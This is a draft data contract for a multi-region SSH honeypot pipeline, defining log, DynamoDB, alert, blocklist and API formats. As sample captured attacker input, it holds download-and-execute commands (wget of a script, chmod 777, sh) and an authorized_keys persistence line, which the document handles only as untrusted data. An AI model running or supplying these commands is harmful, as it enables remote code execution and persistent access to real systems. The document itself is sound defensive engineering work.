# Data contract

**Status:** DRAFT v0.1, for the Day 1 meeting. Nothing here is agreed until
this PR is merged. Points that need a decision are marked **🟡 DECIDE**, and all
of them are collected in [section 10](#10-decide-in-the-meeting).

This file defines every format passed between the three areas, so each of us
can build our part without waiting for the others. **Changing it after merge
needs a PR approved by the producer and the consumer of the format that
changes.**

All examples use made-up data: IPs from the documentation ranges
(`192.0.2.0/24`, `198.51.100.0/24`, `203.0.113.0/24`), ASNs from 64496–64511,
and no real persona values.

## 1. Who produces what

```
Cowrie ─► Fluent Bit ─► S3 raw ─► SQS ─► parser ─► hp-events / hp-sessions
                                           │
                                           └─► Step Functions (gated sessions only)
                                                 ├─► reputation ─► hp-reputation
                                                 ├─► ATT&CK rules ─► hp-unmatched
                                                 ├─► scorer ─► hp-sessions, hp-attackers
                                                 ├─► S3 enriched
                                                 └─► decide ─► blocklist + hp-alerter ─► SNS email
Step Functions run succeeded ─► EventBridge ─► hp-summarize ─► Bedrock ─► hp-sessions.ai_summary
FastAPI ◄─ hp-sessions / hp-attackers / hp-unmatched / hp-events ─► Grafana
```

| # | Format | Producer | Consumers |
|---|---|---|---|
| 3 | Raw log objects in S3 | Member 1 (Fluent Bit) | Member 1 (parser) |
| 4 | Workflow start input | Member 1 (parser) | Member 2 (Step Functions) |
| 5 | DynamoDB tables | Member 2 (tables); M1 and M2 write | Member 3 (API) |
| 6 | Enriched S3 records | Member 2 (workflow) | None today (Athena was dropped on 2026-12-15) |
| 7 | Alert request + email | Member 2 (workflow) → Member 3 (`hp-alerter`) | The team's inboxes |
| 8 | Blocklist | Member 2 (workflow) | Member 3 (API) |
| 9 | API JSON | Member 3 (FastAPI) | Grafana |

## 2. Rules for every record

- **JSON keys** are `snake_case`.
- **Timestamps** are ISO 8601 in UTC with a `Z` suffix:
  `2026-12-01T08:14:02.512331Z` (the same format Cowrie writes). A **day** is
  `YYYY-MM-DD` in UTC.
- **Sensor IDs** are the region codes from [conventions](conventions.md#names-and-tags):
  `use1`, `euw1`, `aps1`.
- **`session_id` = `<sensor>-<cowrie session>`**, for example
  `euw1-3f9a1c2b7d4e`. Cowrie's own 12-hex-character ID is only unique within
  one sensor, and adding the sensor ID makes it unique across the system. It's
  also a valid Step Functions execution name.
- **Countries** are ISO 3166-1 alpha-2 codes (`NL`, `CN`). **Scores** are
  integers from 0 to 100.
- **Order is never guaranteed, and anything can arrive twice.** Every write
  must be idempotent (writing it twice changes nothing) and order-independent
  (a `closed` event may arrive before its `connect`).
- **Attacker strings are untrusted.** Truncate any attacker-controlled string
  to **2,048 characters** before storing it and set `truncated: true`. Never
  interpret these strings: they are stored and displayed as plain text only.
  **🟡 DECIDE** the limit.
- Every DynamoDB item and API response carries `schema_version: 1`.

## 3. Raw logs in S3 (Member 1 → parser)

**Bucket:** the hub's raw bucket (`hp-raw-logs-…`, us-east-1).

**Key:**

```
raw/<sensor>/<YYYY-MM-DD>/<HHMMSS>-<uuid>.jsonl.gz
```

- The sensor's IAM role may write **only** under `raw/<its sensor>/`. That's why
  **the parser takes the sensor ID from the key, never from inside the log**:
  the key prefix is enforced by IAM, but the log content isn't.
- `<YYYY-MM-DD>` and `<HHMMSS>` are UTC, taken from the **first line in that
  upload**, not from each event, so an upload that spans midnight sits under
  the earlier day. Use the key's day only to find objects; the parser uses each
  event's own `timestamp`.
- `<uuid>` is 8 random letters and digits (Fluent Bit's `$UUID`), not a
  standard UUID. Treat it as an opaque string.
- **Besides log objects,** each sensor overwrites one more key, about every
  minute: `raw/<sensor>/heartbeat`, with a record like
  `{"date": "<UTC time>", "heartbeat": "<sensor>"}`. It isn't a log: the key has
  no `.jsonl.gz`, so there's no queue message and the parser never sees it. The
  hub's alarm (`hp-sensor-<sensor>-heartbeat`, `hub/monitoring`) fires when
  no heartbeat has arrived for 10 minutes, so within Done means 7's 15. Anything
  that lists `raw/` must skip it.

**Content:** gzip-compressed JSON Lines. Fluent Bit does **not** parse
Cowrie's output on the sensor; it wraps each line as a string:

```json
{"log": "{\"eventid\":\"cowrie.command.input\",\"input\":\"uname -a\",\"session\":\"3f9a1c2b7d4e\",\"src_ip\":\"203.0.113.45\",\"sensor\":\"euw1\",\"timestamp\":\"2026-12-01T08:15:11.004211Z\",\"message\":\"CMD: uname -a\"}"}
```

**Decided:** the sensor ships this wrapper and never parses attacker-controlled
JSON. The parser reads `log` and parses it inside a try/except, one line at a
time.

**Cowrie events the parser handles:**

| `eventid` | Fields used (besides `session`, `src_ip`, `timestamp`) |
|---|---|
| `cowrie.session.connect` | `src_port`, `dst_port`, `protocol` |
| `cowrie.client.version` | `version` |
| `cowrie.client.kex` | `hassh` |
| `cowrie.login.failed` / `cowrie.login.success` | `username`, `password` |
| `cowrie.command.input` / `cowrie.command.failed` | `input` |
| `cowrie.session.file_download` / `.failed` | `url`, `shasum`, `outfile` |
| `cowrie.session.file_upload` | `filename`, `shasum`, `outfile` |
| `cowrie.direct-tcpip.request` | `dst_ip`, `dst_port` |
| `cowrie.session.closed` | `duration_ms` (milliseconds in Cowrie 3.x; the parser stores `duration_s` = `duration_ms` / 1000) |
| anything else | stored as-is (truncated), not counted |

**Skipped lines:** the parser skips (and counts) a line that isn't the wrapper
above, or whose event lacks a valid `eventid` (`cowrie.…`), `session` (hex),
`src_ip` or `timestamp`.

**Verification:** Cowrie's `sensor_name` is set to the region code. If an
event's `sensor` differs from the key prefix, the event is stored with
`verified: false`, and its session can never put an IP on the blocklist.

**How the parser hears about new objects:** each new object under `raw/` ending
`.jsonl.gz` puts an S3 event notification on the SQS queue `hp-raw-events`
(`infra/live/hub/ingestion`). The message body is S3's JSON:

```json
{"Records": [{"eventSource": "aws:s3", "eventName": "ObjectCreated:Put",
  "s3": {"bucket": {"name": "<raw bucket>"},
         "object": {"key": "raw/euw1/2026-12-01/081402-AbC12345.jsonl.gz", "size": 412}}}]}
```

- `object.key` is **URL-encoded** like a form (decode with `unquote_plus`).
- S3 also sends one `s3:TestEvent` message, with no `Records`, when the
  notification is set up: delete and ignore it.
- A message can arrive twice and in any order.
- `scripts/replay.py` sends the same shape, with `configurationId`
  `hp-replay`; its `object.size` may be missing.

## 4. Workflow start (parser → Step Functions)

The parser starts the workflow when `cowrie.session.closed` arrives **and** the
session passes the gate: `login_success == true` **or** `commands_count >= 1`.

- **Execution name:** the `session_id`. Step Functions Standard refuses a
  second execution with the same name, so a duplicate start does nothing (catch
  `ExecutionAlreadyExists`).
- **Input:**

```json
{
  "session_id": "euw1-3f9a1c2b7d4e",
  "sensor": "euw1",
  "src_ip": "203.0.113.45",
  "closed_at": "2026-12-01T08:16:40.007812Z",
  "schema_version": 1
}
```

The workflow waits 60–90 s, then reads the session's events from `hp-events`
itself, so it also sees events that arrived late.

**Stale sessions:** a sweeper (Member 1) closes any session that has had no new
event for **30 minutes** (`status: "swept"`) and runs the same gate. A swept
session never closed, so its start input has `closed_at` = its
`last_event_ts`. It stays `swept` when late events arrive, unless one of them
is `cowrie.session.closed`.

## 5. DynamoDB tables (created by Member 2; on-demand capacity)

The API only uses `GetItem` and `Query` on these keys and indexes. **Nothing
in the system uses `Scan`.**

### `hp-events`: one item per Cowrie event

| | |
|---|---|
| **Written by** | Parser (M1) |
| **Read by** | Workflow (M2), API `/sessions/{id}` (M3) |
| **PK** | `session_id` (S) |
| **SK** | `event_key` (S) = `<timestamp>#<eventid>#<first 8 hex chars of sha256(raw line)>` |
| **TTL** | `expires_at`, 30 days |

The sort key is built only from the event itself, so writing the same event
twice overwrites the same item. That's what makes it idempotent. `expires_at`
is the event's time plus 30 days.

```json
{
  "session_id": "euw1-3f9a1c2b7d4e",
  "event_key": "2026-12-01T08:15:11.004211Z#cowrie.command.input#9c41e0aa",
  "sensor": "euw1",
  "src_ip": "203.0.113.45",
  "eventid": "cowrie.command.input",
  "ts": "2026-12-01T08:15:11.004211Z",
  "data": {"input": "uname -a"},
  "truncated": false,
  "verified": true,
  "expires_at": 1798704911,
  "schema_version": 1
}
```

### `hp-sessions`: one item per session

| | |
|---|---|
| **Written by** | Parser (M1): summary and geo; workflow (M2): `analysis`; `hp-summarize` (M3): `ai_summary` |
| **Read by** | Workflow (M2), API (M3), `hp-summarize` (M3) |
| **PK** | `session_id` (S) |
| **GSI `by-day`** | PK `day` (S), SK `start_ts` (S). For `/sessions` and `/stats` |
| **GSI `by-ip`** | PK `src_ip` (S), SK `start_ts` (S). Scorer: "worst session from this IP in 7 days" |
| **GSI `open`** (sparse) | PK `open_shard` (S, `"open"` only while the session is open), SK `last_event_ts`. Sweeper |

```json
{
  "session_id": "euw1-3f9a1c2b7d4e",
  "sensor": "euw1",
  "src_ip": "203.0.113.45",
  "day": "2026-12-01",
  "start_ts": "2026-12-01T08:14:02.512331Z",
  "end_ts": "2026-12-01T08:16:40.007812Z",
  "last_event_ts": "2026-12-01T08:16:40.007812Z",
  "duration_s": 157.5,
  "status": "closed",
  "client_version": "SSH-2.0-Go",
  "hassh": "<32 hex chars>",
  "geo": {"country": "NL", "city": "Amsterdam", "lat": 52.37, "lon": 4.89, "asn": 64496, "as_org": "Example Hosting"},
  "login_attempts": 4,
  "login_success": true,
  "commands_count": 6,
  "downloads_count": 1,
  "uploads_count": 0,
  "gated": true,
  "verified": true,
  "events_count": 15,
  "analysis": {
    "analysed_at": "2026-12-01T08:18:12.100000Z",
    "session_score": 55,
    "score_breakdown": {"login": 15, "techniques": 20, "malware": 20},
    "techniques": [
      {"id": "T1105", "name": "Ingress Tool Transfer", "tactic": "command-and-control",
       "evidence": "wget http://198.51.100.7/x.sh -O /tmp/x.sh"},
      {"id": "T1098.004", "name": "SSH Authorized Keys", "tactic": "persistence",
       "evidence": "echo ssh-rsa AAAA... >> ~/.ssh/authorized_keys"}
    ],
    "reputation_status": "ok"
  },
  "ai_summary": {
    "text": "The attacker logged in after 4 attempts, downloaded a script and added an SSH key (T1105, T1098.004). This likely aims at keeping access.",
    "model": "us.amazon.nova-2-lite-v1:0",
    "prompt_version": 1,
    "analysed_at": "2026-12-01T08:18:12.100000Z",
    "generated_at": "2026-12-01T08:18:20.512000Z"
  },
  "schema_version": 1
}
```

- `status` is one of `open`, `closed` or `swept`. `end_ts` and `duration_s`
  come from the closed event, so open and swept sessions don't have them.
- `src_ip`, `start_ts` and `day` come from the session's earliest event.
- `login_attempts` counts failed and successful logins; `commands_count`
  counts `cowrie.command.input` only (`command.failed` repeats a command);
  `downloads_count` and `uploads_count` leave out failed downloads.
- `verified` is true only if every event of the session is.
- `events_count` is the number of events the summary was built from. The parser
  uses it so an older view never replaces a newer one.
- `analysis` exists only for gated sessions.
- `evidence` is the command that matched, truncated to 256 characters.
- `geo` is filled for **every** session (GeoLite2 City + ASN, local lookup).
  `lat`/`lon` feed the world map.
- `ai_summary` is **display-only** and may be wrong: nothing uses it to score,
  block or alert. `hp-summarize` writes it a few seconds after a session's
  analysis, from the analysis and counts only (never the source IP, raw logs
  or events), and only while `analysis.analysed_at` still matches its own
  `analysed_at`. Its `text` is plain text, at most about 600 characters, with
  links, IPs and host names defanged. Sessions analysed before it existed have
  none ([services/summarize](../services/summarize/README.md)).

### `hp-attackers`: one item per source IP (gated sessions only)

| | |
|---|---|
| **Written by** | Scorer and decide steps (M2); `alerted_at` by `hp-alerter` (M3) |
| **Read by** | API (M3), `hp-alerter` (M3) |
| **PK** | `ip` (S) |
| **GSI `by-score`** | PK `kind` (S, always `"attacker"`), SK `attacker_score` (N). Top attackers |
| **GSI `blocked`** (sparse) | PK `block_status` (S, `"active"` only while blocked), SK `block_expires_at` (S). `/blocklist` |

```json
{
  "ip": "203.0.113.45",
  "kind": "attacker",
  "attacker_score": 85,
  "score_breakdown": {"worst_session": 55, "reputation": 30, "multi_sensor": 0},
  "worst_session_id": "euw1-3f9a1c2b7d4e",
  "worst_session_score": 55,
  "worst_session_start_ts": "2026-12-01T08:14:02.512331Z",
  "sensors_seen": ["euw1"],
  "sessions_count": 3,
  "first_seen": "2026-11-30T21:02:44.000000Z",
  "last_seen": "2026-12-01T08:16:40.007812Z",
  "country": "NL",
  "reputation": {"abuse_confidence": 100, "status": "ok", "source": "cache:blacklist", "checked_at": "2026-12-01T08:17:30.000000Z"},
  "block_status": "active",
  "block_reason": "attacker_score 85 >= 70: T1105, T1098.004; AbuseIPDB 100",
  "block_added_at": "2026-12-01T08:18:12.100000Z",
  "block_expires_at": "2026-12-08T08:18:12.100000Z",
  "alerted_at": "2026-12-01T08:18:13.000000Z",
  "scored_at": "2026-12-01T08:18:12.100000Z",
  "version": 3,
  "schema_version": 1
}
```

`version` is the scorer's optimistic lock (`services/scorer/README.md`): it
only writes if `version` is unchanged since it read the item. Other writers
(the decide step, `hp-alerter`) set only their own fields and leave `version`
alone.

### `hp-reputation`: AbuseIPDB cache (Member 2 only)

| | |
|---|---|
| **PK** | `ip` (S) |
| **TTL** | `expires_at`, 7 days |
| **Attributes** | `abuse_confidence` (0–100), `total_reports`, `status` (`ok` / `unknown`), `source` (`blacklist` / `check`, or `quota` / `api-error` for an `unknown`), `checked_at` |

When the daily quota runs out, record `status: "unknown"`. It counts as 0
points and shows as flagged in Grafana.

The workflow step's output (`reputation` in the scorer's input and in
`hp-attackers`) has the same `source`, prefixed `cache:` when it came from
this table (`cache:blacklist`, `cache:check`, `cache:quota`). A fresh lookup
gives `check`, `quota` or `api-error`. Otherwise it's `no key`, `not a
public IP` or `error` (anything else failed)
([`services/reputation`](../services/reputation/README.md)).

### `hp-unmatched`: commands no rule matched

| | |
|---|---|
| **Written by** | ATT&CK rules step (M2) |
| **Read by** | API `/unmatched` (M3) |
| **PK** | `pattern_hash` (S) = first 16 hex chars of sha256(normalized pattern) |
| **SK** | `item` (S): `"summary"`, or `"ip#<ip>"` marker items for counting distinct IPs |
| **GSI `by-count`** | PK `kind` (`"pattern"`, summary items only), SK `count` (N) |

Summary item: `pattern` (≤ 512 chars), `count`, `ip_count`, `first_seen`,
`last_seen`. Coverage lives in one item, `pattern_hash = "_coverage"`, with
`matched_commands` and `total_commands`.

`count` is the number of **sessions** that sent the pattern (repeats within a
session count once), and `ip_count` the number of distinct IPs. Each goes up
only together with a new marker item (`item = "session#<id>"` or
`"ip#<ip>"`), in one transaction, so a retried step changes nothing. The
coverage item uses `session#<id>` markers the same way.

**Normalization** (proposal, Member 2 owns it):

| Replaced | By |
|---|---|
| URLs | `<URL>` |
| IPv4 and IPv6 addresses | `<IP>` |
| File paths | `<PATH>` |
| Hex or base64 runs of 16+ characters | `<BLOB>` |
| Numbers with 4+ digits | `<NUM>` |

Example: `cd /tmp; wget http://198.51.100.7/x.sh; chmod 777 x.sh; sh x.sh` →
`cd <PATH>; wget <URL>; chmod 777 <PATH>; sh <PATH>`

**Distinct IPs:** a conditional put on the `ip#<ip>` marker. Only if it's new
does `ip_count` go up, so retries don't double-count.

## 6. Enriched S3 records (workflow)

```
enriched/<YYYY-MM-DD>/<session_id>.json
```

One JSON object per **gated** session: the `hp-sessions` item, including
`analysis`, plus `attacker_score` at the time of analysis.

These were meant for Athena, which Member 1 dropped on 2026-12-15 (no
functional use: the dashboard and API read DynamoDB). Nothing reads them today.
The workflow still writes them, until [Q24](open-questions.md#q24-do-athena-and-glue-matter-to-anyone-else-and-should-hp-decide-keep-writing-enriched-records)
says otherwise.

## 7. Alerts (workflow → `hp-alerter` → SNS email)

The workflow's **decide** step (M2) invokes `hp-alerter` (M3) when
`attacker_score >= 70`. It sends structured data, never pre-formatted text:

```json
{
  "type": "high_risk_attacker",
  "ip": "203.0.113.45",
  "attacker_score": 85,
  "score_breakdown": {"worst_session": 55, "reputation": 30, "multi_sensor": 0},
  "session_id": "euw1-3f9a1c2b7d4e",
  "sensor": "euw1",
  "country": "NL",
  "techniques": ["T1105", "T1098.004"],
  "sample_commands": ["wget http://198.51.100.7/x.sh -O /tmp/x.sh"],
  "schema_version": 1
}
```

`sample_commands` holds at most 5 entries, each truncated to 200 characters.

`hp-alerter` (M3, [`services/alerter`](../services/alerter/README.md)):
- **Rejects a bad request** (wrong `type` or `schema_version`, an invalid
  `ip`, an `attacker_score` that isn't an integer from 0 to 100) by raising,
  so it shows in the `hp-alerter-errors` alarm. A bad optional field is left
  out of the email (`unknown`, `none`), never copied in.
- **Deduplicates** with a conditional update on `hp-attackers.alerted_at`
  (only if the attacker exists and `alerted_at` is missing or older than
  24 h). It sets no other field, and not `version`. If the email then fails
  to send, it puts `alerted_at` back, so Lambda's retry can send it.
- **Cleans and defangs** attacker text: each sample on one line, without
  control, zero-width or bidi characters, truncated at 200 characters. Then
  `http` becomes `hxxp` (`https` → `hxxps`, `ftp` → `fxp`), and `.` in URL
  hosts, IPv4 addresses and bare host names becomes `[.]`. File names
  (`x.sh`, `a.tar.gz`) and paths keep their dots.
- **Publishes plain text** to the SNS topic `hp-attack-alerts`
  ([`hub/alerts`](../infra/live/hub/alerts/README.md)), which only
  `hp-alerter` may publish to. Each member's email is subscribed in the
  console.

**Subject (fixed, never contains attacker text):**
`[honeypot] High-risk attacker`

**Body:**

```
High-risk attacker detected

IP:         203[.]0[.]113[.]45 (NL)
Score:      85/100  (worst session 55 + reputation 30 + multi-sensor 0)
Sensor:     euw1
Session:    euw1-3f9a1c2b7d4e
Techniques: T1105, T1098.004

Sample commands (attacker-controlled, defanged, do not run):
  wget hxxp://198[.]51[.]100[.]7/x.sh -O /tmp/x.sh

Blocklisted until 2026-12-08 08:18 UTC.

One email per IP per 24 hours. Details: Grafana, Honeypot: sessions.
```

The blocklist line comes from the attacker's `block_status` and
`block_expires_at`. If the IP isn't blocked (its session wasn't verified), it
reads `Not blocklisted: the session isn't verified.` With no sample commands,
the sample block is `No sample commands.`

## 8. Blocklist (workflow → API)

The **decide** step (M2) blocks an IP when **all** of these are true:
- `attacker_score >= 70`;
- the session is `verified`;
- the IP is not on the team allowlist (Parameter Store `/hp/allowlist/team-ips`,
  never in the repo).

It sets `block_status = "active"`, `block_reason`, `block_added_at` and
`block_expires_at` (now + 7 days). A repeat offender gets its expiry pushed
forward. An entry counts as expired once `block_expires_at` is in the past:
the API filters these out, and nothing needs deleting.

## 9. API (FastAPI → Grafana)

Base path `/`; JSON unless noted. Only reachable inside the cluster or through
the SSM port-forward. **Never public.**

**List endpoints** take `limit` (default 50, max 200) and `cursor`, and
return `next_cursor`. Every response is cached for 60 s, and requests that
arrive together for the same thing share one read. `/stats` also keeps each
day before yesterday for 15 minutes, so its counts for those days can be up to
15 minutes old; today and yesterday are always current to the minute.

| Endpoint | Returns |
|---|---|
| `GET /health` | `{"status": "ok"}` |
| `GET /sessions?day=&sensor=&gated=&limit=&cursor=` | Session summaries for one day (default today), newest first |
| `GET /sessions/{session_id}` | The session item plus its `events` (from `hp-events`) |
| `GET /stats?days=7` | Aggregates for dashboards (below) |
| `GET /blocklist` | Active entries. `?format=txt` gives one IP per line |
| `GET /unmatched?limit=` | Coverage plus top patterns |

With `sensor` or `gated`, `/sessions` reads on until `limit` sessions match
(at most 20,000 read for one request), so a short page with a `next_cursor`
means that cap was reached, not the end of the day.

`/sessions` returns `{"day", "items": [...], "next_cursor", "schema_version"}`;
items have the same fields as `hp-sessions`, without
`analysis.techniques[].evidence`. `/sessions/{id}` adds `events` (oldest
first, at most 2,000) and `events_truncated`. `/stats?days=N` covers the last
N days, today included (1 to 30), and adds `truncated` and `generated_at`.

`/stats`:

```json
{
  "window": {"from": "2026-11-25", "to": "2026-12-01", "days": 7},
  "totals": {"sessions": 15230, "gated_sessions": 812, "login_success": 640,
             "commands": 5120, "downloads": 210, "unique_ips": 4021},
  "by_sensor": [{"sensor": "use1", "sessions": 6010, "gated": 300}],
  "by_day": [{"day": "2026-12-01", "sensor": "use1", "sessions": 900}],
  "by_country": [{"country": "NL", "sessions": 2100}],
  "top_techniques": [{"id": "T1082", "name": "System Information Discovery", "sessions": 420}],
  "top_attackers": [{"ip": "203.0.113.45", "attacker_score": 85, "country": "NL", "sensors_seen": ["euw1"]}],
  "sensor_health": [{"sensor": "use1", "last_event_at": "2026-12-01T08:16:40Z", "minutes_since": 1}],
  "schema_version": 1
}
```

`/blocklist`:

```json
{
  "entries": [
    {"ip": "203.0.113.45", "attacker_score": 85,
     "reason": "attacker_score 85 >= 70: T1105, T1098.004; AbuseIPDB 100",
     "added_at": "2026-12-01T08:18:12Z", "expires_at": "2026-12-08T08:18:12Z"}
  ],
  "schema_version": 1
}
```

`/unmatched`:

```json
{
  "coverage": {"matched_commands": 4410, "total_commands": 5120, "pct": 86.1},
  "patterns": [{"pattern": "cd <PATH>; wget <URL>; chmod 777 <PATH>; sh <PATH>",
                "count": 37, "ip_count": 12, "last_seen": "2026-12-01T08:10:02Z"}],
  "schema_version": 1
}
```

**Which endpoint feeds which Grafana panel:**

| Panel | Endpoint and field |
|---|---|
| World map | `/stats` → `by_country` (Geomap's "lookup by country code" places it) |
| Region comparison | `/stats` → `by_sensor`, `by_day` |
| Top techniques | `/stats` → `top_techniques` |
| Top attackers / blocklist | `/stats` → `top_attackers`, `/blocklist` |
| Session detail (table panels only) | `/sessions`, `/sessions/{id}`; the AI summary row reads `ai_summary.text` |
| Sensor health | `/stats` → `sensor_health` |
| Unmatched commands (table panel only) | `/unmatched` |

## 10. Decide in the meeting

Each item shows the proposal and the owner. Tick it, or change it, in this PR.

- [x] **Raw line wrapper:** Fluent Bit ships `{"log": "<raw line>"}` without
  parsing on the sensor. *(M1)*
  - Why: the sensor never parses attacker-controlled JSON; the parser does it
    line by line inside a try/except. This is also what Fluent Bit's `tail`
    input produces by default: each line goes into a `log` key.
- [x] **Session IDs:** `session_id = <sensor>-<cowrie session>`. *(M1, M2)*
  **M1 agrees; needs M2's approval on this PR.**
  - Why: Cowrie's 12-hex ID is only unique per sensor; adding the region code
    makes it unique system-wide, and it stays a valid Step Functions execution
    name (letters, digits, `-`, max 80 characters).
- [x] **Sensor identity:** taken from the S3 key; a mismatch inside the log
  sets `verified: false`. *(M1)*
  - Why: the key prefix is enforced by IAM, the log content isn't.
- [ ] **Truncation:** fields 2,048 characters, evidence 256, alert samples 200.
  *(all)*
- [x] **Stale-session timeout:** 30 min. *(M1)*
  - Why: Fluent Bit uploads about every minute and the workflow waits
    60–90 s, so 30 min of silence means the session is really gone (for
    example a sensor restart), not just slow. For comparison, Cowrie v3.1.5's
    `cowrie.cfg.dist` sets `[honeypot] idle_timeout = 180` (seconds: "when
    logged in sessions are terminated for being idle"), so a live session
    can't sit silent anywhere near 30 min.
- [ ] **Retention:** events TTL 30 days; reputation cache 7 days. *(M2)*
- [ ] **Thresholds:** alert and blocklist at `attacker_score >= 70`; blocks
  last 7 days; at most 1 alert per IP per 24 h. *(M2, M3)*
- [ ] **Technique severity weights** within the 25-point techniques budget.
  Member 2 proposes the table. *(M2)*
  - **Proposed** (`services/attack-rules/README.md`): low 2, medium 5,
    high 10 points per technique, summed and capped at 25. T1078 (valid
    accounts) is tagged but scores 0, since `login` already gives 15.
- [ ] **Normalization placeholders** for unmatched commands. *(M2)*
  - **Proposed:** the section 5 table as written, with IPs including an
    optional `:port`, and `<BLOB>` only for runs that look encoded (digits and
    mixed case, or `+`/`=`), so long plain words stay readable.
- [x] **Alert boundary:** the workflow invokes `hp-alerter` with structured
  data, and M3 formats, deduplicates and sends. *(M2, M3)*
- [ ] **`/stats` source:** computed from `by-day` GSI queries (with a projection
  of only the fields it needs) plus a 60 s cache. If Day-3 volume makes that
  slow, we add counters instead. *(M3)*
  - **2026-12-15:** at about 38,000 sessions in 7 days, the Overview took one
    to two minutes to load. The cause was six panels each starting the same
    read, not the queries themselves: now they share one read, and days
    before yesterday are kept for 15 minutes. Counters are still the next
    step if a single read gets slow.
